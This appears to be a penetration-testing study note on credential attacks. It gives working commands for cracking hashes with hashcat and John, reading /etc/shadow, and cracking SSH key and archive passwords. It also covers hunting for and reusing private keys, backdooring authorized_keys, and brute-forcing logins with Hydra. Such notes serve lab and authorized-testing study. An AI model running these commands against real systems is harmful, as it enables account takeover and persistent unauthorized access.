# 07 — Credentials

## Identifying the Hash

Before cracking, confirm the algorithm.

```bash
hashcat --identify <hash>
```

**Common `/etc/shadow` prefixes:**

|Prefix|Algorithm|
|---|---|
|`$1$`|MD5crypt|
|`$2y$`|bcrypt|
|`$5$`|SHA-256crypt|
|`$6$`|SHA-512crypt|
|`$y$`|yescrypt|

**Salted vs unsalted:**

- **Salted** (e.g. `/etc/shadow` hashes) — must brute-force; rainbow tables don't work
- **Unsalted** (e.g. a raw MD5 or SHA-256 dump) — can use rainbow tables or online lookups

---

## Online Lookup (unsalted hashes only)

|Site|Notes|
|---|---|
|[crackstation.net](https://crackstation.net/)|MD5, SHA-1, SHA-256, NTLM, LM|
|[hashes.com](https://hashes.com/)|Large database, many algorithms|

---

## Hashcat

GPU-accelerated — much faster than John for raw hashes.

See [[hashcat.md]] for full mode table.

```bash
# Dictionary attack
hashcat -m <mode> -a 0 <hashfile> <wordlist>

# Example: SHA-256
hashcat -m 1400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# With rules (applies mutations: capitalise, append numbers, etc.)
hashcat -m 1400 -a 0 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Show results after session
hashcat -m 1400 hash.txt --show
```

---

## John the Ripper

Better than Hashcat for formats that need preprocessing (shadow files, zip archives, SSH keys).

```bash
# Basic dictionary attack
john --wordlist=/usr/share/wordlists/rockyou.txt <hashfile>

# Specify format explicitly
john --format=sha256 --wordlist=rockyou.txt hash.txt

# Single crack mode — mutates the username to guess the password
# Prefix hash with username: mike:1efee03cdcb96d90ad48ccc7b8666033
john --single --format=raw-md5 hash.txt

# Show cracked passwords
john --show hash.txt

# Custom rules (defined in /etc/john/john.conf)
john --wordlist=rockyou.txt --rule=PoloPassword hash.txt
```

### Cracking /etc/shadow

John needs both `/etc/passwd` and `/etc/shadow` — combine them with `unshadow`:

```bash
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=/usr/share/wordlists/rockyou.txt combined.txt
```

### Cracking Archives and Keys

```bash
# Zip
zip2john archive.zip > zip.hash
john --wordlist=rockyou.txt zip.hash

# RAR
rar2john archive.rar > rar.hash
john --wordlist=rockyou.txt rar.hash

# SSH private key passphrase
ssh2john id_rsa > ssh.hash
john --wordlist=rockyou.txt ssh.hash
```

---

## SSH Key Abuse

### Find Private Keys

```bash
find /home -name "id_rsa" 2>/dev/null
find /root -name "id_rsa" 2>/dev/null
# Also check: id_ecdsa, id_ed25519
```

### Use a Found Key

```bash
# Fix permissions — SSH refuses keys that are too open
chmod 600 id_rsa

# Attempt direct login
ssh -i id_rsa <user>@<target>
```

### Crack an Encrypted Key

An encrypted key starts with `Proc-Type: 4,ENCRYPTED` or `BEGIN OPENSSH PRIVATE KEY` with encryption metadata.

```bash
ssh2john id_rsa > ssh.hash
john --wordlist=rockyou.txt ssh.hash
```

### Test Key Reuse

Found a private key? Try it against all local users and any other internal hosts you can reach.

```bash
ssh -i id_rsa user2@localhost
ssh -i id_rsa <user>@<internal-host>
```

### Backdoor via authorized_keys

If you have write access to `~/.ssh/authorized_keys` on the target:

```bash
# Generate your own keypair
ssh-keygen -t rsa -b 4096 -f backdoor_key

# Append your public key to target's authorized_keys
echo "<contents of backdoor_key.pub>" >> /home/<user>/.ssh/authorized_keys

# Login
ssh -i backdoor_key <user>@<target>
```

---

## Brute Force — Hydra

See [[11-CHEATSHEETS/hydra]] for full syntax reference.

```bash
# SSH
hydra -l <user> -P rockyou.txt ssh://<target>

# FTP
hydra -l <user> -P rockyou.txt ftp://<target>

# HTTP POST login form
hydra -l admin -P rockyou.txt <target> \
  http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"

# Multiple users from file
hydra -L users.txt -P rockyou.txt ssh://<target>
```